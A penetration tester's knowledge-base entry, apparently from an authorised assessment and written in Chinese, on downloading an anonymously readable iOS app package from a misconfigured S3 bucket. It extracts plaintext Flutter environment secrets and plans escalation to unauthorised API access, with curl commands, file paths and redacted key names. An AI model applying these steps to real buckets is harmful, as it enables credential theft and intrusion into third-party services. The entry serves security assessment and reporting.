# 白标平台 S3 桶 ios_ipa/*.ipa 匿名可读 → Flutter 包内明文多环境密钥

> 同一桶的「匿名 ListBucket + 逐对象 ACL 品牌配置可读」打法见 kb id 1550；
> 本条补的是**另一个利用面**：`ios_ipa/` 前缀下的安装包对象本身对匿名放开，
> 且包内 Flutter `assets/env/*.env` 为明文，直接给出一批可横向的密钥。
> 脱敏说明：所有密钥值一律替换为 `<REDACTED>`，只保留键名与结构（键名本身即是复用价值）。

## 0. 目标形态
- 桶：`<bucket>`（`<region>`，本例 sa-east-1），白标 SaaS 平台的 API/静态资源桶，virtual-hosted style
- 前缀：`ios_ipa/` 下若干 `.ipa`（同桶另有 `white-label/`、`banners/`、`customer-picture/` 等）
- 根因：ListBucket 匿名放开之外，`ios_ipa/*.ipa` 对象 ACL 亦为 AllUsers READ（逐对象 ACL，其他敏感对象可能仍 403）
- 影响：**匿名完整下载 iOS 安装包**（本例 107,424,859B），包内明文 dotenv 泄露多环境密钥与内部主机名；无任何凭据

## 1. 匿名对象元数据（先定性，再决定是否下大包）
```bash
B=https://<bucket>.s3.<region>.amazonaws.com
curl -s --noproxy '*' -I "$B/ios_ipa/<app>.ipa"
```
实测回显（脱敏）：
```
HTTP/1.1 200 OK
Accept-Ranges: bytes
Content-Length: 107424859
ETag: "<md5-of-object>"
```
判据：`200` + `Accept-Ranges: bytes` + 完整 `Content-Length` ⇒ 匿名 GetObject 成立。
`403` + `<Code>AccessDenied</Code>` ⇒ 该对象私有，不要外推"整桶私有"。

## 2. 完整下载 + 完整性固定
此前一次只下到 46MB 就断，误以为对象不完整；实际是客户端/连接截断。
```bash
curl -s --noproxy '*' -C - -o <app>.ipa "$B/ios_ipa/<app>.ipa"   # 反复续传到大小一致
md5sum <app>.ipa
# <md5-of-object>  <app>.ipa       ← 与 ETag 一致
unzip -t <app>.ipa | tail -1
# No errors detected in compressed data of <app>.ipa.
```
要点：
- 单段上传时 `ETag == md5(对象)`，可据此证明"完整且未被篡改"；
- `ETag` 带 `-<n>` 表示分片上传，此时 ETag ≠ md5，改用 `Content-Length` + `unzip -t`；
- 先 HEAD 拿权威大小，再 `curl -C -` 对齐，比"看下到多少"可靠。

## 3. 解包：Flutter IPA 的 env 固定路径
```bash
unzip -q <app>.ipa -d ext
ls ext/Payload/*.app/Frameworks/App.framework/flutter_assets/assets/env/
# base.env  dev.env  hml.env  preprod.env  prod.env
```
非 Flutter 包改看 `Payload/*.app/Info.plist`、`Frameworks/*.bundle`、`assets/`；Android 对应 `lib/*/libapp.so` 的 `strings` 与 `assets/`。

## 4. 泄露的键名清单（值已脱敏）
`prod.env` 类（生产环境）：
```
FLUTTER_APP_UNAUTHENTICATED_SECRET_KEY=<REDACTED>   # 平台「未认证接口」签名密钥（最高价值）
FLUTTER_APP_GENIAL_ANALYSIS_AUTH=<REDACTED>          # base64 基本认证 → <app>.prd:<REDACTED>
NEW_ONBOARDING_SECRET=<REDACTED>
NEW_ONBOARDING_KEY=<REDACTED>
ALLOWME_API_KEY=<REDACTED>
UNICO_PROJECT_J_API_KEY=<REDACTED>                   # KYC 供应商
UNICO_HOST_INFO=<REDACTED>
UNICO_HOST_KEY=<REDACTED>
```
`base.env` 类（所有环境共用）：
```
NEOWAY_ID=<REDACTED>            # SMS 网关账号
NEOWAY_SECRET_KEY=<REDACTED>
```
其他同类键（结构可复用）：`UNLEASH_CLIENT_KEY`、`ELASTICPRESS_BASIC_AUTH`（base64）、`GOOGLE_PLACES_KEY`、`ONESIGNAL_APP_ID`、各环境 `X_HASH` / `Origin` 头令牌、`*.prd` / `*.hml` 内部 API 主机名、BRB 类 `client_id`。

## 5. 与同桶其他发现的对照（别夸大、也别漏）
| 对象 | 结果 |
|---|---|
| `/?list-type=2&max-keys=1000` | 200 `<ListBucketResult>`，2552 key（见 kb 1550） |
| `white-label/_prd/<tenant>.json` | 200 / 261B，仅品牌 logo/配色 |
| `Cadastros.json.json`、`churn/lista-clientes-churn.csv` | 403 AccessDenied（263B） |
| `ios_ipa/<app>.ipa` | **200 / 107,424,859B，匿名完整下载** |
教训：`ios_ipa` 在列举里只有 5 个 key，容易在"其他敏感对象都 403"后跳过；必须逐前缀取一个对象 HEAD 试读。

## 6. 密钥活性：未验证，且不应去验证
- 涉及第三方生产服务（SMS 网关、KYC、支付/营销），主动调用等于打第三方，**只记录不触碰**；
- 可在平台自己的 homolog 环境验证签名类密钥（`*_UNAUTHENTICATED_SECRET_KEY`、`X_HASH`）；
- 报告里必须写"活性未验证"，不要把"拿到密钥"升级成"可发短信/可过 KYC"。

## 7. 降噪（材料里已确认的事实）
- 对该 IPA 全量 `grep -i 'sicoob|keycloak|autenticacao'` **0 命中** ⇒ 该包与本次被评估方的品牌/认证体系无关，属白标平台的通用分发包；
- 因此本条定性为"白标平台侧凭据泄露"，不要写成"某银行 App 泄露"。

## 8. 后续动作
1. 用 env 里的 `*.prd` / `*.hml` 主机名 + `client_id` 产出 API 地图，区分 homolog 与生产（homolog 常更弱）。
2. 优先验证 `*_UNAUTHENTICATED_SECRET_KEY` / `X_HASH` 能否给"免登录"接口签名，这是从"信息泄露"升级到"未授权访问"的最短路径。
3. 拿到的 base64 基本认证先离线解码看用户名形态（`<app>.<env>:<口令>`），判断它守的是哪个内部端点（分析/日志/ES）。
4. 换同桶其他前缀（`apk/`、`ota/`、`builds/`、`shared/`）重复第 1–4 步。